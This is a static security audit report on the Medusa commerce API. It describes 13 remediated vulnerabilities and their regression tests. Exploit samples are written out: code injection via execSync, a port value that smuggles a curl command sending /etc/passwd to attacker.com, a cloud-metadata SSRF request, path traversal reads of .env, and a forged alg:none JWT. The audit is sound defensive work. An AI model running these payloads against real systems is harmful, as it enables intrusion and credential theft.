# Security Audit — Executive Summary

**Project:** Medusa Commerce Platform (Node.js / TypeScript Monorepo)
**Scope:** `packages/medusa/src/api/` — admin routes, auth subsystem, global middleware
**Date:** March 25, 2026
**Methodology:** Static code analysis
**Status:** ✅ All 13 findings remediated · 80 regression tests passing

---

## Overview

A static security review of the API layer identified **13 vulnerabilities** spanning
6 Critical, 3 High, and 4 Medium severity. The most severe findings permitted
**unauthenticated remote code execution** through a chain of permissive CORS →
code injection, and **full authentication bypass** via JWT algorithm confusion
combined with a hardcoded fallback secret.

All findings have been patched and covered by a dedicated regression test suite
(`jest.security.config.js`, 7 spec files, 80 assertions).

### Risk Distribution

| Severity  | Count  | Remediated   |
| --------- | ------ | ------------ |
| Critical  | 6      | ✅ 6/6       |
| High      | 3      | ✅ 3/3       |
| Medium    | 4      | ✅ 4/4       |
| **Total** | **13** | **✅ 13/13** |

### Attack-Chain Highlights

1. **Drive-by RCE** — Finding #7 (CORS reflection) allowed any website visited
   by a logged-in admin to issue credentialed requests to `/admin/diagnostics`,
   chaining into #1 (code injection) or #2 (command injection) for full server
   compromise with zero direct interaction.
2. **Auth bypass → admin takeover** — Finding #6 (JWT `alg:none` + hardcoded
   secret) let an attacker mint arbitrary 7-day admin tokens without any prior
   access.
3. **Arbitrary file read/write** — Findings #4/#5 combined to read secrets
   (`.env`, SSH keys) and drop webshells via path traversal.

---

## Findings

### CRITICAL

---

#### #1 — Remote Code Execution via `new Function()`

|                 |                                                                   |
| --------------- | ----------------------------------------------------------------- |
| **CWE**         | CWE-94 (Code Injection) / CWE-95 (Eval Injection)                 |
| **CVSS (est.)** | 9.9                                                               |
| **Location**    | `packages/medusa/src/api/admin/diagnostics/route.ts:90` — `PATCH` |

**Description**
User-supplied `config` string was passed directly into
`new Function("return " + config)()`, executing arbitrary JavaScript in the
Node.js process with full server privileges.

**Exploit**

```http
PATCH /admin/diagnostics
{"config":"(process.mainModule.require('child_process').execSync('id').toString())"}
```

**Remediation**
Replaced dynamic code evaluation with `JSON.parse()` followed by Zod schema
validation restricting input to a flat object of `string | number | boolean`
values.

**Regression Test**
`src/api/admin/diagnostics/__tests__/route.spec.ts` — 5 cases including a
sentinel-variable check proving payloads never execute.

---

#### #2 — OS Command Injection via Unsanitized Port

|                 |                                                                  |
| --------------- | ---------------------------------------------------------------- |
| **CWE**         | CWE-78 (OS Command Injection)                                    |
| **CVSS (est.)** | 9.8                                                              |
| **Location**    | `packages/medusa/src/api/admin/diagnostics/route.ts:48` — `POST` |

**Description**
The `host` parameter was regex-validated, but `port` was interpolated into a
shell command (`exec("nc -zv -w 3 ${host} ${port}")`) with no validation. Shell
metacharacters in `port` executed arbitrary OS commands.

**Exploit**

```http
POST /admin/diagnostics
{"host":"example.com","port":"443; curl attacker.com/$(cat /etc/passwd|base64)"}
```

**Remediation**
Switched from `exec` (spawns shell) to `execFile` (direct process spawn, args
as array). Added `/^\d{1,5}$/` validation + range check (≤65535) on `port`.
Added DNS resolution with private-range blocking to prevent internal pivoting.

**Regression Test**
`src/api/admin/diagnostics/__tests__/route.spec.ts` — 7 cases covering
semicolon, pipe, command substitution, and `execFile` argument-array assertion.

---

#### #3 — Server-Side Request Forgery

|                 |                                                                 |
| --------------- | --------------------------------------------------------------- |
| **CWE**         | CWE-918 (SSRF)                                                  |
| **CVSS (est.)** | 8.6                                                             |
| **Location**    | `packages/medusa/src/api/admin/diagnostics/route.ts:17` — `GET` |

**Description**
Unvalidated `url` query parameter was passed to `fetch()`. An attacker could
reach cloud metadata endpoints (`http://169.254.169.254/`), internal services,
localhost-bound admin ports, or `file://` URIs. Response title and status code
were leaked in the JSON response.

**Exploit**

```http
GET /admin/diagnostics?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**Remediation**
Layered defenses: (1) protocol allowlist (`http`/`https` only), (2)
config-driven hostname allowlist, (3) DNS resolution with rejection of
RFC1918/loopback/link-local/multicast ranges (defeats DNS rebinding),
(4) `redirect: "manual"` to prevent redirect-based bypass, (5) 5-second
timeout.

**Regression Test**
`src/api/admin/diagnostics/__tests__/route.spec.ts` — 8 cases covering
`file://`, `gopher://`, metadata IP, DNS rebinding to 127.0.0.1/10.x/
169.254.x, IPv6 loopback, and IPv4-mapped IPv6.

---

#### #4 — Path Traversal (Arbitrary File Read)

|                 |                                                             |
| --------------- | ----------------------------------------------------------- |
| **CWE**         | CWE-22 (Path Traversal)                                     |
| **CVSS (est.)** | 8.1                                                         |
| **Location**    | `packages/medusa/src/api/admin/uploads/route.ts:50` — `GET` |

**Description**
`path.join(uploadsDir, req.query.path)` does not neutralize `..` segments. A
request for `?path=../../../../etc/passwd` resolved to `/etc/passwd` and was
served via `res.sendFile()`.

**Exploit**

```http
GET /admin/uploads?path=../../.env
GET /admin/uploads?path=../../../../etc/passwd
```

**Remediation**
Added `resolveWithinDir()` helper: resolves the path with `path.resolve()`
then verifies the result starts with `baseDir + path.sep`. Throws
`NOT_ALLOWED` on any boundary violation. Added `isFile()` guard.

**Regression Test**
`src/api/admin/uploads/__tests__/route.spec.ts` — 5 cases covering `../`,
absolute paths, nested traversal, plus a positive case for legitimate files.

---

#### #5 — Path Traversal (Arbitrary File Write) + Unrestricted Upload

|                 |                                                             |
| --------------- | ----------------------------------------------------------- |
| **CWE**         | CWE-22 / CWE-434 (Unrestricted File Upload)                 |
| **CVSS (est.)** | 9.1                                                         |
| **Location**    | `packages/medusa/src/api/admin/uploads/route.ts:75` — `PUT` |

**Description**
`file.originalname` (attacker-controlled, unsanitized by Multer) was used
directly as the output path component. A filename of
`../../src/api/admin/backdoor/route.ts` would write outside `uploads/raw/`.
No extension allowlist — `.js`/`.sh` files were accepted.

**Exploit**
Multipart upload with `filename="../../../../app/src/api/evil/route.ts"` →
persistent RCE on next server restart.

**Remediation**
Filenames are now server-generated (`ulid() + ext`); `originalname` is never
used as a path component. Added extension allowlist (`.png`, `.jpg`, `.pdf`,
`.csv`, etc.).

**Regression Test**
`src/api/admin/uploads/__tests__/route.spec.ts` — 5 cases covering `.js`/`.sh`
rejection, no-extension rejection, ULID filename format assertion, and
directory-containment check.

---

#### #6 — JWT Algorithm Confusion + Hardcoded Fallback Secret

|                 |                                                                             |
| --------------- | --------------------------------------------------------------------------- |
| **CWE**         | CWE-347 (Improper Signature Verification) / CWE-798 (Hardcoded Credentials) |
| **CVSS (est.)** | 9.8                                                                         |
| **Location**    | `packages/medusa/src/api/auth/utils/generate-jwt-token.ts:14-24`            |

**Description**
Two compounding flaws in `refreshSessionToken()`:

1. `jwt.decode()` read `header.alg` from the **unverified** token and passed it
   to `jwt.verify({algorithms:[alg]})`. Attacker sets `alg:"none"` → signature
   check bypassed entirely.
2. Fallback secret `"medusa_jwt_secret_default_2024"` was used when
   `JWT_SECRET` was unset — trivially forgeable tokens.

**Exploit**

```
{"alg":"none","typ":"JWT"}.{"actor_id":"admin_1","actor_type":"user"}.
→ receive fresh 7-day admin token
```

**Remediation**
Hard-pinned `algorithms: ["HS256"]` in `jwt.verify()` — never trust the token
header. Removed hardcoded fallback; `configSecret` is now a required
parameter, throwing `UNEXPECTED_STATE` if missing.

**Regression Test**
`src/api/auth/utils/__tests__/generate-jwt-token.spec.ts` — 8 cases covering
`alg:none`, `HS512` rejection, wrong-secret rejection, legacy-default-secret
rejection, and missing-secret throw.

---

### HIGH

---

#### #7 — Permissive CORS with Credential Reflection

|                 |                                                |
| --------------- | ---------------------------------------------- |
| **CWE**         | CWE-942 (Permissive Cross-Domain Policy)       |
| **CVSS (est.)** | 8.1                                            |
| **Location**    | `packages/medusa/src/api/middlewares.ts:76-88` |

**Description**
`reflectOriginCors` echoed any incoming `Origin` header with
`Access-Control-Allow-Credentials: true` on `/admin/diagnostics*`. A malicious
site visited by a logged-in admin could issue credentialed cross-origin
requests — chaining directly into findings #1–#3 for drive-by RCE.

**Remediation**
Deleted `reflectOriginCors` and the custom matcher. Diagnostics now falls
under the framework's built-in `adminCors` allowlist (`router.ts:493`).

**Regression Test**
`src/api/__tests__/middlewares.spec.ts` — source-inspection assertions that
the function and matcher cannot be reintroduced.

---

#### #8 — Stack Trace Disclosure in Global Error Handler

|                 |                                                      |
| --------------- | ---------------------------------------------------- |
| **CWE**         | CWE-209 (Information Exposure Through Error Message) |
| **CVSS (est.)** | 5.3                                                  |
| **Location**    | `packages/medusa/src/api/middlewares.ts:90-97`       |

**Description**
`verboseErrorHandler` returned `err.stack` in every JSON error response
globally. Leaked absolute file paths, dependency versions, internal module
structure, and occasionally variable values.

**Remediation**
Stack traces only emitted when `NODE_ENV === "development"`. 5xx error
messages replaced with a generic string in production (4xx `MedusaError`
messages preserved — designed to be user-safe).

**Regression Test**
`src/api/__tests__/middlewares.spec.ts` — behavioural tests verifying
production responses contain neither stack traces nor internal error messages.

---

#### #9 — Regular Expression Denial of Service

|                 |                                                                 |
| --------------- | --------------------------------------------------------------- |
| **CWE**         | CWE-1333 (Inefficient Regular Expression Complexity)            |
| **CVSS (est.)** | 6.5                                                             |
| **Location**    | `packages/medusa/src/api/admin/diagnostics/route.ts:74` — `PUT` |

**Description**
`/^([a-zA-Z]+\s?)+$/` exhibits catastrophic backtracking (nested quantifier
with overlapping alternation). Input like `"a".repeat(40) + "!"` blocked the
Node.js event loop indefinitely, DoS-ing the single-threaded server.

**Remediation**
Rewrote as linear-time `/^[a-zA-Z]+(?: [a-zA-Z]+)*$/` with a 200-char length
cap.

**Regression Test**
`src/api/admin/diagnostics/__tests__/route.spec.ts` — timing assertion
(`< 100ms`) on the classic ReDoS payload.

---

### MEDIUM

---

#### #10 — Open Redirect

|                 |                                                                   |
| --------------- | ----------------------------------------------------------------- |
| **CWE**         | CWE-601 (Open Redirect)                                           |
| **CVSS (est.)** | 5.4                                                               |
| **Location**    | `packages/medusa/src/api/auth/session/route.ts:28` — `GET`/`POST` |

**Description**
`section` query parameter was concatenated into a `Location` header without
validation. `?section=//evil.com` produced a protocol-relative redirect usable
for phishing or OAuth token theft. The `POST` handler's `return_to` body field
had the same flaw.

**Remediation**
`GET`: `section` restricted to `/^[a-zA-Z0-9_-]{1,64}$/`.
`POST`: `return_to` validated by `isSafeRelativePath()` — must start with
single `/`, no `//`, no `/\`, no `..`, no CRLF.

**Regression Test**
`src/api/auth/session/__tests__/route.spec.ts` — 14 cases covering
protocol-relative, absolute URL, traversal, backslash trick, CRLF, and
overlong input.

---

#### #11 — HTTP Response Splitting / Header Injection

|                 |                                                             |
| --------------- | ----------------------------------------------------------- |
| **CWE**         | CWE-113 (HTTP Response Splitting)                           |
| **CVSS (est.)** | 4.7                                                         |
| **Location**    | `packages/medusa/src/api/admin/uploads/route.ts:56` — `GET` |

**Description**
Filename derived from user input was interpolated unescaped into
`Content-Disposition`. Quotes/semicolons could break out of the header value.

**Remediation**
Sanitized filename with `[^\w.\-] → _`, added RFC 5987 `filename*=UTF-8''...`
encoding.

**Regression Test**
`src/api/admin/uploads/__tests__/route.spec.ts` — verifies quotes and
semicolons are stripped from the emitted header.

---

#### #12 — Mass Assignment in Auth Provider Update

|                 |                                                                                |
| --------------- | ------------------------------------------------------------------------------ |
| **CWE**         | CWE-915 (Improperly Controlled Modification of Object Attributes)              |
| **CVSS (est.)** | 6.3                                                                            |
| **Location**    | `packages/medusa/src/api/auth/[actor_type]/[auth_provider]/update/route.ts:17` |

**Description**
Entire `req.body` was spread into `updateData` before calling
`authService.updateProvider()`. No body validator was registered. An attacker
could inject `entity_id`, `auth_identity_id`, `provider_metadata`, or
`app_metadata` to escalate privileges.

**Remediation**
Added `UpdateProviderRequest` Zod validator rejecting reserved keys
(`entity_id`, `auth_identity_id`, `provider`, `provider_metadata`,
`app_metadata`, `id`). Wired into middleware chain; route now reads
`req.validatedBody`.

**Regression Test**
`src/api/auth/__tests__/validators.spec.ts` — 10 cases covering each reserved
key individually and in combination.

---

#### #13 — Unauthenticated Feature-Flag Enumeration

|                 |                                                          |
| --------------- | -------------------------------------------------------- |
| **CWE**         | CWE-200 (Exposure of Sensitive Information)              |
| **CVSS (est.)** | 4.3                                                      |
| **Location**    | `packages/medusa/src/api/admin/feature-flags/route.ts:4` |

**Description**
`export const AUTHENTICATE = false` made `/admin/feature-flags` publicly
readable, exposing which experimental/security features were active — useful
for targeting known-vulnerable flag-gated code paths.

**Remediation**
Removed the `AUTHENTICATE = false` opt-out. Endpoint now requires standard
admin authentication via the framework router.

**Regression Test**
`src/api/admin/feature-flags/__tests__/route.spec.ts` — asserts the
`AUTHENTICATE` export is absent.

---

## Files Modified

### Source (9 files)

```
packages/medusa/src/api/admin/diagnostics/route.ts
packages/medusa/src/api/admin/uploads/route.ts
packages/medusa/src/api/admin/feature-flags/route.ts
packages/medusa/src/api/auth/utils/generate-jwt-token.ts
packages/medusa/src/api/auth/session/route.ts
packages/medusa/src/api/auth/[actor_type]/[auth_provider]/update/route.ts
packages/medusa/src/api/auth/validators.ts
packages/medusa/src/api/auth/middlewares.ts
packages/medusa/src/api/middlewares.ts
```

### Tests (7 spec files + 5 mocks + 1 config)

```
packages/medusa/jest.security.config.js
packages/medusa/src/api/__tests__/middlewares.spec.ts
packages/medusa/src/api/__tests__/__mocks__/*.ts
packages/medusa/src/api/admin/diagnostics/__tests__/route.spec.ts
packages/medusa/src/api/admin/uploads/__tests__/route.spec.ts
packages/medusa/src/api/admin/feature-flags/__tests__/route.spec.ts
packages/medusa/src/api/auth/__tests__/validators.spec.ts
packages/medusa/src/api/auth/session/__tests__/route.spec.ts
packages/medusa/src/api/auth/utils/__tests__/generate-jwt-token.spec.ts
```

---

## Running the Regression Suite

```bash
cd packages/medusa
yarn jest --config jest.security.config.js
```

Expected: **7 suites, 80 tests, all passing.**

---

## Recommendations Beyond Scope

1. **Rotate JWT secrets** — any deployment that ever ran without
   `JWT_SECRET` set may have tokens signed with the hardcoded default still
   in circulation.
2. **Audit `/admin/diagnostics` necessity** — consider removing the endpoint
   entirely or gating it behind a superadmin RBAC policy; network probes from
   the API server are inherently high-risk.
3. **Add CSP + SameSite=Strict cookies** — defense-in-depth against future
   CORS/XSS regressions.
4. **Enable Dependabot/Snyk** — several transitive deps flagged deprecation
   warnings during test setup.
5. **Add the security Jest config to CI** — wire `jest.security.config.js`
   into the PR check pipeline so regressions fail the build.
